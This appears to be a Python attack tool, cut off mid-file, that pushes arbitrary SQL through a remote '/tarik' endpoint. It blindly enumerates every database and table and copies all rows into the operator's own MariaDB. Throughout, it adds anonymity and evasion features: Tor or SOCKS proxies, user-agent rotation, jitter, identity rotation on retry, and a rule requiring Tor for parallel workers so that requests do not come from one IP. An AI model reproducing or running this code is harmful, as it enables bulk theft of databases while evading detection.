#!/usr/bin/env python3
"""
DUMPSTER — hit endpoint /tarik & blind dump.

Bisa jalan DENGAN atau TANPA layer security:
  - tanpa  : koneksi langsung, header minimal (default).
  - dengan : pakai modul `security.py` (proxy + UA rotation + jitter) lewat
             flag --secure (atau otomatis bila --proxy/--jitter diberikan).

Mulai dari nol: tidak tahu ada database/tabel/kolom apa pun. Semua ditemukan
lewat query `information_schema` ke endpoint, lalu tiap tabel di-SELECT dan
dirakit jadi INSERT. Karena endpoint sudah meng-convert tipe ke JSON, literal
SQL direkonstruksi memakai DATA_TYPE kolom hasil discovery.

Tujuan tulis: MariaDB destination (DEST_DB_* di .env). Konfigurasi endpoint
via .env: TARIK_ENDPOINT/KUNCI/VERIFY.

Contoh:
    python3 blind_dump_http.py --list                      # tanpa security
    python3 blind_dump_http.py --db seed_random_db          # -> MariaDB tujuan
    python3 blind_dump_http.py --secure --db seed_random_db # pakai layer security
    python3 blind_dump_http.py --proxy socks5h://127.0.0.1:9050 --jitter 0.3,1.5
    python3 blind_dump_http.py --secure --anon-selftest     # intip konfig security
"""

import argparse
import datetime
import json
import os
import signal
import ssl
import sys
import threading
import time
import urllib.request
import urllib.error


# ---------------------------------------------------------------------------
# Logging deskriptif: tiap baris bercap waktu + level + indent. Semua ke stderr
# (stdout dipakai --list). _STAGE menyimpan "posisi sedang apa" untuk konteks
# error bila ada kegagalan.
# ---------------------------------------------------------------------------
_T0 = time.monotonic()
_STAGE = {"desc": "inisialisasi"}


def log(msg, level="*", indent=0):
    if LIVE is not None:
        LIVE.clear_line()          # bersihkan baris heartbeat dulu biar rapi
    el = time.monotonic() - _T0
    sys.stderr.write(f"[{el:6.1f}s][{level}] {'  ' * indent}{msg}\n")
    sys.stderr.flush()


def stage(desc, indent=0):
    """Tandai posisi kerja saat ini (untuk konteks error) lalu umumkan."""
    _STAGE["desc"] = desc
    log(desc + " ...", "*", indent)


def sql_brief(sql, n=64):
    s = " ".join(str(sql).split())
    return s[:n] + ("…" if len(s) > n else "")


# ---------------------------------------------------------------------------
# ReqLog — transcript SEMUA request/response ke file (JSONL, realtime, flush
# tiap baris). Menyimpan juga exchange TERAKHIR untuk ditampilkan saat gagal.
# Tidak menafsirkan apa pun — hanya merekam fakta mentah.
# ---------------------------------------------------------------------------
class ReqLog:
    def __init__(self, path=None, max_resp=100_000):
        self.path = path
        self.max_resp = max_resp           # 0 = tanpa batas
        self.n = 0
        self.last = None
        self._lock = threading.Lock()
        self._fh = open(path, "a", encoding="utf-8") if path else None

    def _trunc(self, s):
        if s is None or not self.max_resp or len(s) <= self.max_resp:
            return s
        return s[:self.max_resp] + f"…<+{len(s) - self.max_resp} char dipotong>"

    def record(self, method, url, payload, status=None, latency=None,
               response=None, error=None, phase=None):
        if isinstance(payload, bytes):
            payload = payload.decode("utf-8", "replace")
        with self._lock:
            self.n += 1
            rec = {
                "ts": datetime.datetime.now().isoformat(timespec="milliseconds"),
                "n": self.n, "method": method, "url": url, "status": status,
                "latency_s": round(latency, 3) if latency is not None else None,
                "phase": phase, "payload": payload,
                "response": self._trunc(response), "error": error,
            }
            self.last = rec
            if self._fh:
                self._fh.write(json.dumps(rec, ensure_ascii=False) + "\n")
                self._fh.flush()

    def close(self):
        if self._fh:
            try:
                self._fh.close()
            except Exception:
                pass


REQLOG = ReqLog()   # diganti di main() bila transcript aktif


def dump_last_exchange():
    """Cetak exchange endpoint TERAKHIR apa adanya: payload, response,
    metadata (status/latency/fase). Tanpa tafsiran."""
    rec = REQLOG.last
    if not rec:
        log("(belum ada request ke endpoint)", "ERR")
        return
    stat = rec["status"] if rec["status"] is not None else "(TAK ADA RESPONS)"
    log(f"--- exchange endpoint terakhir (#{rec['n']}) ---", "ERR")
    log(f"url     : {rec['url']}", "ERR")
    log(f"status  : {stat} | latency: {rec['latency_s']}s | fase: {rec['phase']}",
        "ERR")
    log(f"payload : {rec['payload']}", "ERR")
    if rec["error"]:
        log(f"error   : {rec['error']}", "ERR")
    resp = rec["response"]
    if resp is None:
        log("response: (tidak ada — request gagal sebelum dapat jawaban)", "ERR")
    else:
        shown = resp if len(resp) <= 600 else (
            resp[:600] + f"…<+{len(resp) - 600} char; lengkap di transcript>")
        log(f"response: {shown}", "ERR")


# ---------------------------------------------------------------------------
# Live monitor — heartbeat 1 baris yang menunjukkan: sedang di SISI KITA (LOKAL)
# atau MENUNGGU ENDPOINT (NET), berapa lama, dan total request. Daemon thread.
# Selalu menghitung request (walau tampilan --live off) untuk ringkasan akhir.
# ---------------------------------------------------------------------------

def _fmt_mmss_live(seconds):
    """Format seconds as '2m14s' (or '45s' if < 60). Used by Live."""
    s = int(seconds)
    if s < 60:
        return f"{s}s"
    return f"{s // 60}m{s % 60:02d}s"


class Live:
    def __init__(self, enabled=False):
        self.enabled = enabled
        self.phase = "LOKAL"
        self.op = "inisialisasi"
        self.req_count = 0
        self.net_total = 0.0
        self.local_total = 0.0
        self._t0 = time.monotonic()
        self._op_start = self._t0
        self._lock = threading.Lock()
        self._stop = threading.Event()
        self._thread = None
        self._last_len = 0

        # --- parallel mode state ---
        self.parallel = False
        self.tty = sys.stderr.isatty()
        self.workers = {}          # wid -> dict(phase, op, op_start, req, has_task_label)
        self.ident_map = {}        # thread ident -> wid
        self.grand_total = 0
        self.rows_done = 0
        self.retries = 0
        self.deferred = 0
        self.title = ""
        self._nworkers = 0
        self._last_block = 0      # lines painted in last parallel repaint
        self._last_plain_ts = 0.0 # timestamp of last non-TTY plain line

    def enable_parallel(self, title, nworkers):
        """Switch to parallel dashboard mode. Aman dipanggil SETELAH start():
        render loop mengecek self.parallel tiap tick."""
        with self._lock:
            # bersihkan sisa heartbeat 1-baris (mode sekuensial) bila ada,
            # supaya dashboard mengambil alih layar dengan bersih.
            if self._last_len:
                sys.stderr.write("\r" + " " * self._last_len + "\r")
                sys.stderr.flush()
                self._last_len = 0
            self.parallel = True
            self.title = title
            self._nworkers = nworkers

    def register_worker(self, wid):
        """Bind calling thread's ident to wid; create worker slot. Call from worker thread."""
        ident = threading.get_ident()
        with self._lock:
            self.ident_map[ident] = wid
            self.workers[wid] = {
                "phase": "IDLE",
                "op": "-",
                "op_start": time.monotonic(),
                "req": 0,
                "has_task_label": False,
            }

    def set_task(self, wid, label):
        """Set a nice task label for a worker before it starts fetching."""
        with self._lock:
            w = self.workers.get(wid)
            if w is None:
                return
            w["op"] = label
            w["op_start"] = time.monotonic()
            w["has_task_label"] = True

    def set_idle(self, wid):
        """Mark worker as idle (between tasks)."""
        with self._lock:
            w = self.workers.get(wid)
            if w is None:
                return
            w["phase"] = "IDLE"
            w["op"] = "-"
            w["op_start"] = time.monotonic()
            w["has_task_label"] = False

    def add_rows(self, n):
        """Accumulate rows written (used as on_rows in parallel mode)."""
        with self._lock:
            self.rows_done += n

    def set_total(self, grand):
        """Set grand total rows (call before run_parallel)."""
        with self._lock:
            self.grand_total = grand

    def note_retry(self):
        """Record a transient retry."""
        with self._lock:
            self.retries += 1

    def note_deferred(self):
        """Record a deferred table."""
        with self._lock:
            self.deferred += 1

    def start(self):
        if self.enabled and self._thread is None:
            self._thread = threading.Thread(target=self._run, daemon=True)
            self._thread.start()

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=1.5)
        self.flush()
        self.clear_line()

    def _accumulate(self, now):
        dt = now - self._op_start
        if self.phase == "NET":
            self.net_total += dt
        else:
            self.local_total += dt
        self._op_start = now

    def _set(self, phase, op):
        with self._lock:
            self._accumulate(time.monotonic())
            self.phase = phase
            self.op = op

    def flush(self):
        with self._lock:
            self._accumulate(time.monotonic())

    def begin_net(self, op):
        with self._lock:
            self.req_count += 1
        self._set("NET", op)
        # Parallel: update the calling worker's state
        if self.parallel:
            ident = threading.get_ident()
            with self._lock:
                wid = self.ident_map.get(ident)
                if wid is not None:
                    w = self.workers.get(wid)
                    if w is not None:
                        w["phase"] = "NET"
                        w["op_start"] = time.monotonic()
                        w["req"] += 1
                        # Only overwrite op if no set_task label is active
                        if not w["has_task_label"]:
                            w["op"] = op

    def end_net(self):
        self._set("LOKAL", "memproses hasil")
        # Parallel: flip worker to LOCAL
        if self.parallel:
            ident = threading.get_ident()
            with self._lock:
                wid = self.ident_map.get(ident)
                if wid is not None:
                    w = self.workers.get(wid)
                    if w is not None:
                        w["phase"] = "LOCAL"
                        w["op_start"] = time.monotonic()

    def set_local(self, op):
        self._set("LOKAL", op)
        # Parallel: update worker phase based on op content
        if self.parallel:
            ident = threading.get_ident()
            with self._lock:
                wid = self.ident_map.get(ident)
                if wid is not None:
                    w = self.workers.get(wid)
                    if w is not None:
                        w["phase"] = "RETRY" if op.startswith("backoff") else "LOCAL"
                        w["op"] = op
                        w["op_start"] = time.monotonic()
                        w["has_task_label"] = False

    def _snapshot_locked(self, now):
        """Build state dict for render_dashboard \u2014 CALLER must hold self._lock."""
        import progress as _prog
        elapsed = now - self._t0
        rows_done = self.rows_done
        grand_total = self.grand_total
        rate = rows_done / elapsed if elapsed > 0 else 0.0
        remaining = grand_total - rows_done
        eta = _prog.fmt_eta(remaining / rate) if rate > 0 else "?"
        in_flight = sum(1 for w in self.workers.values() if w["phase"] == "NET")
        workers_list = [
            {
                "wid": wid,
                "phase": w["phase"],
                "op": w["op"],
                "op_elapsed": now - w["op_start"],
                "req": w["req"],
            }
            for wid, w in self.workers.items()
        ]
        return {
            "title": self.title,
            "nworkers": self._nworkers,
            "elapsed": elapsed,
            "rows_done": rows_done,
            "grand_total": grand_total,
            "rate": rate,
            "eta": eta,
            "in_flight": in_flight,
            "retries": self.retries,
            "deferred": self.deferred,
            "workers": workers_list,
        }

    def _snapshot(self):
        """Build state dict for render_dashboard (acquires lock internally)."""
        now = time.monotonic()
        with self._lock:
            return self._snapshot_locked(now)

    def _paint_parallel(self):
        """Repaint the multi-line dashboard block on TTY \u2014 fully atomic under lock."""
        import parallel as _par
        now = time.monotonic()
        with self._lock:
            # sapu sisa heartbeat 1-baris bila transisi dari mode sekuensial
            if self._last_len:
                sys.stderr.write("\r" + " " * self._last_len + "\r")
                self._last_len = 0
            state = self._snapshot_locked(now)
            lines = _par.render_dashboard(state)
            block = "\n".join(lines) + "\n"
            if self._last_block > 0:
                sys.stderr.write(f"\x1b[{self._last_block}A\x1b[J")
            sys.stderr.write(block)
            sys.stderr.flush()
            self._last_block = len(lines)

    def _paint_plain_parallel(self):
        """Emit a single plain-text progress line for non-TTY parallel mode."""
        import progress as _prog
        now = time.monotonic()
        with self._lock:
            elapsed = now - self._t0
            rows_done = self.rows_done
            grand_total = self.grand_total
            rate = rows_done / elapsed if elapsed > 0 else 0.0
            in_flight = sum(1 for w in self.workers.values() if w["phase"] == "NET")
            retries = self.retries
        pct = 0 if grand_total <= 0 else int(rows_done / grand_total * 100)
        rate_h = _prog.human_count(int(rate))
        rows_h = _prog.human_count(rows_done)
        total_h = _prog.human_count(grand_total)
        mmss = _fmt_mmss_live(elapsed)
        remaining = grand_total - rows_done
        eta = _prog.fmt_eta(remaining / rate) if rate > 0 else "?"
        sys.stderr.write(
            f"[live {mmss}] done {rows_h}/{total_h} {pct}%"
            f" {rate_h}/s ETA {eta}"
            f" | in-flight {in_flight} retries {retries}\n"
        )
        sys.stderr.flush()

    def _render(self):
        with self._lock:
            el = time.monotonic() - self._t0
            opdt = time.monotonic() - self._op_start
            tag = ("\u23f3 MENUNGGU ENDPOINT" if self.phase == "NET"
                   else "\u2699 SISI KITA")
            return (f"[live {el:5.0f}s] {tag} {opdt:4.1f}s | {self.op} "
                    f"| req#{self.req_count} "
                    f"net~{self.net_total:.0f}s lokal~{self.local_total:.0f}s")

    def _run(self):
        # Cek mode TIAP iterasi: start() bisa dipanggil saat masih sekuensial,
        # lalu enable_parallel() membalik ke dashboard di tengah jalan.
        while not self._stop.wait(0.5 if self.parallel else 1.0):
            if self.parallel:
                if not self.enabled:
                    continue
                if self.tty:
                    self._paint_parallel()
                else:
                    now = time.monotonic()
                    if now - self._last_plain_ts >= 5.0:
                        self._paint_plain_parallel()
                        self._last_plain_ts = now
            else:
                # Sequential single-line path (unchanged)
                self._paint(self._render())

    def _paint(self, line):
        if not self.enabled:
            return
        with self._lock:
            pad = max(0, self._last_len - len(line))
            sys.stderr.write("\r" + line + " " * pad)
            sys.stderr.flush()
            self._last_len = len(line)

    def clear_line(self):
        if not self.enabled:
            return
        if self.parallel:
            with self._lock:
                if self._last_block > 0:
                    sys.stderr.write(f"\x1b[{self._last_block}A\x1b[J")
                    sys.stderr.flush()
                    self._last_block = 0
        else:
            with self._lock:
                if self._last_len:
                    sys.stderr.write("\r" + " " * self._last_len + "\r")
                    sys.stderr.flush()
                    self._last_len = 0


LIVE = Live(enabled=False)   # diganti di main() sesuai flag --live


def load_dotenv():
    """Loader .env minimal (stdlib). Cari di cwd, dir script, lalu parent-nya."""
    here = os.path.dirname(os.path.abspath(__file__))
    for path in (os.path.join(os.getcwd(), ".env"),
                 os.path.join(here, ".env"),
                 os.path.join(os.path.dirname(here), ".env")):
        if not os.path.isfile(path):
            continue
        with open(path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, v = line.split("=", 1)
                os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))
        return path
    return None


def load_security_module():
    """Import modul security.py dari folder script (opsional)."""
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import security
    return security


def load_progress_module():
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import progress
    return progress


SYSTEM_SCHEMAS = {
    "information_schema", "performance_schema", "mysql", "sys",
}

BOOKKEEPING_PREFIX = "_dumpster"


def is_bookkeeping(table_name):
    """Tabel state milik dumpster sendiri (checkpoint) — jangan di-discover/dump."""
    return str(table_name).startswith(BOOKKEEPING_PREFIX)


def validate_workers(nworkers, has_remote):
    """Tegakkan aturan paralel: >1 worker WAJIB transport remote (Tor/proxy).
    Warn bila >8. SystemExit bila melanggar."""
    if nworkers <= 1:
        return None
    if not has_remote:
        log("--workers > 1 diblokir tanpa transport remote (Tor/proxy). "
            "Paralel = banyak request anonim; tanpa Tor/proxy itu burst dari "
            "satu IP. Pakai --tor/--proxy, atau --workers 1.", "ERR")
        sys.exit(2)
    if nworkers > 8:
        log(f"--workers {nworkers}: beban Tor + DB sumber + jejak {nworkers} "
            f"exit IP. Pastikan max_connections sumber cukup.", "!")
    return None


# klasifikasi DATA_TYPE (dari information_schema.columns.DATA_TYPE)
NUMERIC_TYPES = {
    "int", "bigint", "smallint", "tinyint", "mediumint",
    "decimal", "float", "double", "year", "bool", "boolean",
}
BINARY_TYPES = {
    "binary", "varbinary", "blob", "tinyblob", "mediumblob",
    "longblob", "bit", "geometry", "point", "linestring", "polygon",
}
DATETIME_TYPES = {"datetime", "timestamp"}


# ---------------------------------------------------------------------------
# Pause: Ctrl-C graceful. Handler set flag; loop dump berhenti di sela batch.
# Ctrl-C kedua -> KeyboardInterrupt (abort). autocommit: baris yang sudah
# commit tetap; resume aman karena offset diturunkan dari COUNT(*) dest.
# ---------------------------------------------------------------------------
_STOP = {"flag": False}


class Paused(Exception):
    pass


def install_pause_handler():
    def handler(signum, frame):
        if _STOP["flag"]:
            raise KeyboardInterrupt
        _STOP["flag"] = True
        sys.stderr.write("\n[pause] menyelesaikan batch berjalan lalu "
                         "berhenti... (Ctrl-C lagi = abort)\n")
    signal.signal(signal.SIGINT, handler)


# ---------------------------------------------------------------------------
# Klien endpoint — transport. Memakai SecurityLayer bila diberikan, kalau None
# jalan polos (opener langsung + header minimal).
# ---------------------------------------------------------------------------
def plain_opener(verify=True):
    if not verify:
        sys.stderr.write("[WARN] verifikasi TLS dimatikan (verify=False) — "
                         "rentan MITM.\n")
    ctx = (ssl.create_default_context() if verify
           else ssl._create_unverified_context())
    return urllib.request.build_opener(
        urllib.request.ProxyHandler({}),
        urllib.request.HTTPSHandler(context=ctx))


class Tarik:
    def __init__(self, endpoint, kunci="direct", verify=True, timeout=60,
                 security=None, retries=2, retry_wait=3.0, rotate_on_retry=True):
        self.url = endpoint
        self.kunci = kunci
        self.timeout = timeout
        self.security = security
        self.retries = max(0, int(retries))     # jumlah percobaan ULANG
        self.retry_wait = float(retry_wait)      # backoff dasar (×nomor percobaan)
        self.rotate_on_retry = rotate_on_retry
        # Mode secure: SecurityLayer.fetch() mengelola sesinya sendiri (rotasi
        # identitas, cookie jar bersih, OPSEC lint, jitter). Mode polos: opener.
        if not security:
            self.opener = plain_opener(verify)

    def _send(self, payload, headers):
        """Satu kali kirim. Return (status, text) bila DAPAT respons (termasuk
        4xx/5xx). Melempar exception bila tak ada respons (timeout/koneksi)."""
        if self.security:
            return self.security.fetch(
                "POST", self.url, data=payload, headers=headers,
                timeout=self.timeout)
        req = urllib.request.Request(
            self.url, data=payload, headers=headers, method="POST")
        try:
            with self.opener.open(req, timeout=self.timeout) as resp:
                return (getattr(resp, "status", 200),
                        resp.read().decode("utf-8"))
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def query(self, sql):
        """Kirim SQL, kembalikan hasil JSON. Retry HANYA untuk kegagalan
        transient (tak ada respons: timeout/koneksi) — dgn backoff + ganti
        circuit. HTTP 4xx/5xx = jawaban nyata server, TIDAK di-retry."""
        payload = json.dumps({"kunci": self.kunci, "sql": sql}).encode("utf-8")
        headers = {"Content-Type": "application/json"}

        attempt = 0
        while True:
            attempt += 1
            LIVE.begin_net(sql_brief(sql))
            t0 = time.monotonic()
            try:
                status, text = self._send(payload, headers)
            except Exception as e:  # noqa: BLE001 — tak ada respons
                lat = time.monotonic() - t0
                REQLOG.record("POST", self.url, payload, status=None,
                              latency=lat, response=None,
                              error=f"{type(e).__name__}: {e}", phase="NET")
                if attempt > self.retries:
                    raise
                wait = self.retry_wait * attempt
                log(f"request gagal (percobaan {attempt}/{self.retries + 1}): "
                    f"{type(e).__name__}: {e}", "!")
                if self.security and self.rotate_on_retry:
                    try:
                        self.security.new_identity()
                        log("ganti circuit/identitas untuk percobaan ulang", "*")
                    except Exception:  # noqa: BLE001
                        pass
                LIVE.note_retry()
                LIVE.set_local(f"backoff {wait:.0f}s sebelum retry")
                log(f"tunggu {wait:.0f}s lalu coba lagi...", "*")
                time.sleep(wait)
                continue

            lat = time.monotonic() - t0
            LIVE.end_net()
            REQLOG.record("POST", self.url, payload, status=status,
                          latency=lat, response=text, error=None, phase="LOKAL")
            if status >= 400:
                try:
                    detail = json.loads(text).get("detail", text)
                except Exception:
                    detail = text
                detail = str(detail)
                if len(detail) > 800:
                    detail = detail[:800] + f"… (+{len(detail) - 800} char dipotong)"
                raise RuntimeError(f"endpoint error [HTTP {status}] pada SQL:\n"
                                   f"  {sql}\n  -> {detail}")
            return json.loads(text)


# ---------------------------------------------------------------------------
# Util SQL
# ---------------------------------------------------------------------------
def sql_lit(s):
    """Literal string untuk dipakai di dalam WHERE discovery."""
    return "'" + str(s).replace("\\", "\\\\").replace("'", "''") + "'"


def quote_val(s):
    """Quote+escape nilai string jadi literal SQL untuk INSERT."""
    s = (str(s).replace("\\", "\\\\")
               .replace("'", "\\'")
               .replace("\n", "\\n")
               .replace("\r", "\\r")
               .replace("\x00", "\\0")
               .replace("\x1a", "\\Z"))
    return "'" + s + "'"


def fmt_value(val, data_type):
    """Rekonstruksi literal SQL dari nilai JSON + tipe kolom."""
    if val is None:
        return "NULL"

    dt = (data_type or "").lower()

    if dt in BINARY_TYPES:
        s = str(val)
        # endpoint mengirim "0x" + hex; "0x" kosong tak valid
        return s if s not in ("0x", "") else "''"

    if dt in NUMERIC_TYPES:
        if isinstance(val, bool):
            return "1" if val else "0"
        return str(val)

    if dt in DATETIME_TYPES:
        # datetime di-ISO-kan jadi "YYYY-MM-DDTHH:MM:SS" -> ganti T jadi spasi
        return quote_val(str(val).replace("T", " "))

    # date, time, char, varchar, text, enum, set, json, dll -> string
    return quote_val(str(val))


# ---------------------------------------------------------------------------
# Discovery (semua lewat information_schema, fully-qualified)
# ---------------------------------------------------------------------------
def discover_databases(t, include_system=False):
    stage("Discovery database (information_schema.schemata)")
    rows = t.query("SELECT schema_name AS s FROM information_schema.schemata "
                   "ORDER BY schema_name")
    dbs = [r["s"] for r in rows]
    if not include_system:
        dbs = [d for d in dbs if d not in SYSTEM_SCHEMAS]
    log(f"{len(dbs)} database: {', '.join(dbs) or '(kosong)'}", "+")
    return dbs


def discover_tables(t, db):
    stage(f"Discovery tabel di `{db}`", indent=1)
    rows = t.query(
        "SELECT table_name AS n, table_type AS tt "
        "FROM information_schema.tables "
        f"WHERE table_schema = {sql_lit(db)} "
        "ORDER BY FIELD(table_type,'BASE TABLE','VIEW'), table_name")
    res = [(r["n"], r["tt"]) for r in rows if not is_bookkeeping(r["n"])]
    nbase = sum(1 for _, tt in res if tt != "VIEW")
    log(f"{len(res)} objek: {nbase} tabel, {len(res) - nbase} view", "+", 1)
    return res


def discover_columns(t, db, table):
    rows = t.query(
        "SELECT column_name AS n, data_type AS d "
        "FROM information_schema.columns "
        f"WHERE table_schema = {sql_lit(db)} AND table_name = {sql_lit(table)} "
        "ORDER BY ordinal_position")
    return [(r["n"], r["d"]) for r in rows]


def discover_pk(t, db, table):
    rows = t.query(
        "SELECT column_name AS n FROM information_schema.statistics "
        f"WHERE table_schema = {sql_lit(db)} AND table_name = {sql_lit(table)} "
        "AND index_name = 'PRIMARY' ORDER BY seq_in_index")
    return [r["n"] for r in rows]


def discover_pk_bounds(t, db, table, pk_col):
    """MIN/MAX PK numerik di sumber, untuk partisi pk_range. (None, None) bila kosong."""
    rows = t.query(f"SELECT MIN(`{pk_col}`) AS lo, MAX(`{pk_col}`) AS hi "
                   f"FROM `{db}`.`{table}`")
    r = rows[0]
    return r.get("lo"), r.get("hi")


def build_table_meta(t, db, name, src_rows):
    """Kumpulkan metadata satu tabel untuk parallel.build_plan."""
    columns = discover_columns(t, db, name)
    col_types = {c[0]: c[1] for c in columns}
    pk = discover_pk(t, db, name)
    meta = {"db": db, "table": name, "pk_cols": pk, "col_types": col_types,
            "columns": columns, "rows": src_rows, "min_pk": None, "max_pk": None}
    import parallel as PL
    if PL.choose_lane(pk, col_types) == "pk_range":
        meta["min_pk"], meta["max_pk"] = discover_pk_bounds(t, db, name, pk[0])
    return meta


def order_by_clause(pk_cols, n_cols):
    """ORDER BY deterministik: pakai PK bila ada, else semua kolom
    posisional (1..n). Syarat agar OFFSET-resume stabil antar-run."""
    if pk_cols:
        return ", ".join(f"`{c}`" for c in pk_cols)
    return ", ".join(str(i) for i in range(1, n_cols + 1))


def get_create(t, db, table, is_view):
    kind = "VIEW" if is_view else "TABLE"
    rows = t.query(f"SHOW CREATE {kind} `{db}`.`{table}`")
    row = rows[0]
    # kunci hasil SHOW CREATE: "Create Table" / "Create View"
    stmt = None
    for k in ("Create Table", "Create View", "Create View "):
        if k in row:
            stmt = row[k]
            break
    if stmt is None:  # fallback: value string terpanjang
        stmt = max((v for v in row.values() if isinstance(v, str)), key=len)

    # Strip qualifier db sumber agar objek mendarat di db tujuan saat remap
    # (mis. VIEW `seed_random_db`.`latest` -> VIEW `latest`). Seperti mysqldump.
    return stmt.replace(f"`{db}`.", "")


def table_count(t, db, table):
    rows = t.query(f"SELECT COUNT(*) AS c FROM `{db}`.`{table}`")
    return rows[0]["c"]


# ---------------------------------------------------------------------------
# Dump data (paginasi via LIMIT/OFFSET)
# ---------------------------------------------------------------------------
def dump_table_data(t, db, table, columns, sink, batch, progress, src_n=None):
    """Dump data satu tabel via OFFSET. Resume: offset awal = COUNT(*) dest.
    Pause: berhenti di sela batch bila _STOP diset (raise Paused)."""
    col_names = [c[0] for c in columns]
    col_types = {c[0]: c[1] for c in columns}
    col_list = ", ".join(f"`{c}`" for c in col_names)

    pk = discover_pk(t, db, table)
    order = order_by_clause(pk, len(col_names))

    if src_n is None:
        src_n = table_count(t, db, table)    # COUNT(*) eksak (denominator)
    done = sink.count_dest(table)            # resume offset (baris sudah di dest)
    progress.start_table(table, src_n, done)
    if done >= src_n:
        progress.finish_table()
        return

    offset = done
    while offset < src_n:
        if _STOP["flag"]:
            progress.paused()
            raise Paused()
        _STAGE["desc"] = (f"dump `{db}`.`{table}` "
                          f"(batch offset {offset}/{src_n})")
        rows = t.query(
            f"SELECT {col_list} FROM `{db}`.`{table}` "
            f"ORDER BY {order} LIMIT {batch} OFFSET {offset}")
        if not rows:
            break
        values = ["(" + ", ".join(fmt_value(r[c], col_types[c])
                                  for c in col_names) + ")" for r in rows]
        sink.execute(f"INSERT INTO `{table}` ({col_list}) VALUES\n"
                     + ",\n".join(values))
        offset += len(rows)
        progress.update(len(rows))
    progress.finish_table()


# ---------------------------------------------------------------------------
# Sink — tujuan tulis hasil dump
# ---------------------------------------------------------------------------
def idempotent_ddl(ddl, is_view):
    """Ubah DDL hasil SHOW CREATE jadi idempotent (resume-safe, tanpa DROP)."""
    if is_view:
        return ddl.replace("CREATE ", "CREATE OR REPLACE ", 1)
    return ddl.replace("CREATE TABLE ", "CREATE TABLE IF NOT EXISTS ", 1)


def create_views_with_retry(sink, ddl):
    """Buat view dgn ULANG-COBA sampai tak ada kemajuan, menyelesaikan
    dependensi antar-view tanpa parsing SQL. `ddl`: dict {nama_view: ddl_string}.
    Return (created_list, failed_dict). failed_dict kosong bila semua berhasil;
    bila buntu (tak ada kemajuan di satu putaran), berisi {nama: error_terakhir}."""
    pending = list(ddl.keys())
    created = []
    rnd = 0
    while pending:
        rnd += 1
        _STAGE["desc"] = f"buat view (putaran {rnd})"
        still, last_err = [], {}
        for name in pending:
            try:
                sink.execute(ddl[name])
                created.append(name)
            except Exception as e:  # noqa: BLE001
                still.append(name)
                last_err[name] = e
        log(f"putaran {rnd}: {len(pending) - len(still)} view dibuat, "
            f"{len(still)} tertunda", "+", 2)
        if len(still) == len(pending):
            return created, last_err          # buntu: tak ada kemajuan
        pending = still
    return created, {}


class MariaDBSink:
    """Tulis dump LANGSUNG ke MariaDB tujuan, resume-safe."""
    def __init__(self, conf):
        import pymysql
        self.label = f"{conf['user']}@{conf['host']}:{conf['port']}"
        self.conn = pymysql.connect(autocommit=True, **conf)
        self.cur = self.conn.cursor()
        self.cur.execute("SET FOREIGN_KEY_CHECKS=0")

    def execute(self, sql):
        self.cur.execute(sql)

    def ensure_database(self, db, fresh=False):
        if fresh:
            self.cur.execute(f"DROP DATABASE IF EXISTS `{db}`")
        self.cur.execute(f"CREATE DATABASE IF NOT EXISTS `{db}` "
                         f"DEFAULT CHARACTER SET utf8mb4")
        self.cur.execute(f"USE `{db}`")

    def count_dest(self, table):
        self.cur.execute(f"SELECT COUNT(*) FROM `{table}`")
        return int(self.cur.fetchone()[0])

    def ensure_checkpoint(self):
        """Tabel bookkeeping per-DB tujuan. Dipanggil setelah USE <db>."""
        self.cur.execute(
            "CREATE TABLE IF NOT EXISTS `_dumpster_done` ("
            " tbl VARCHAR(255) NOT NULL,"
            " lo BIGINT NOT NULL,"
            " hi BIGINT NOT NULL,"
            " n  BIGINT NOT NULL,"
            " ts TIMESTAMP DEFAULT CURRENT_TIMESTAMP,"
            " PRIMARY KEY (tbl, lo, hi)) ENGINE=InnoDB")

    def record_done(self, table, lo, hi, n):
        """Catat satu jendela PK selesai (dipanggil writer SETELAH data commit)."""
        self.cur.execute(
            "INSERT IGNORE INTO `_dumpster_done` (tbl, lo, hi, n) "
            "VALUES (%s, %s, %s, %s)", (table, int(lo), int(hi), int(n)))

    def load_done(self, table):
        """Set of (lo, hi) jendela yang sudah tercatat untuk satu tabel."""
        self.cur.execute(
            "SELECT lo, hi FROM `_dumpster_done` WHERE tbl=%s", (table,))
        return {(int(lo), int(hi)) for lo, hi in self.cur.fetchall()}

    def max_pk(self, table, pk_col):
        """MAX(pk) di tujuan untuk resume keyset; None bila kosong."""
        self.cur.execute(f"SELECT MAX(`{pk_col}`) FROM `{table}`")
        v = self.cur.fetchone()[0]
        return v

    def finish(self):
        self.cur.close()
        self.conn.close()
        sys.stderr.write(f"\nSelesai -> MariaDB {self.label}\n")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    load_dotenv()

    ap = argparse.ArgumentParser(
        description="Dumpster: hit endpoint /tarik & blind dump "
                    "(dengan/tanpa layer security)")
    # --- source (endpoint) ---
    ap.add_argument("--endpoint", default=os.environ.get("TARIK_ENDPOINT"),
                    help="URL lengkap endpoint /tarik (default dari TARIK_ENDPOINT)")
    ap.add_argument("--url", default=None,
                    help="base URL (alternatif --endpoint; ditambah '/tarik')")
    ap.add_argument("--kunci", default=os.environ.get("TARIK_KUNCI", "direct"))
    ap.add_argument("--verify", action="store_true",
                    default=str(os.environ.get("TARIK_VERIFY", "")).lower()
                    in ("1", "true", "yes", "on"),
                    help="verifikasi TLS (default dari TARIK_VERIFY)")
    ap.add_argument("--db", default=None, help="batasi ke satu database sumber")
    ap.add_argument("--include-system", action="store_true")
    ap.add_argument("--list", action="store_true", help="list saja, tanpa dump")
    ap.add_argument("--no-create", action="store_true")
    ap.add_argument("--batch", type=int, default=10000)
    # --- destination ---
    ap.add_argument("--dest-db", default=os.environ.get("DEST_DB_NAME"),
                    help="nama database tujuan (override; default dari DEST_DB_NAME)")
    ap.add_argument("--fresh", action="store_true",
                    help="DROP DATABASE tujuan dulu (mulai dari 0, bukan resume)")
    # --- layer security (opsional) ---
    sec = ap.add_argument_group("layer security (opsional)")
    sec.add_argument("--secure", action="store_true",
                     help="(now default; kept for backward compatibility; "
                          "security is always on unless --no-secure)")
    sec.add_argument("--no-secure", action="store_true",
                     help="paksa NONAKTIF walau --proxy/--jitter diberikan")
    sec.add_argument("--proxy", default=None,
                     help="socks5h://host:port | socks5:// | socks4a:// | http://"
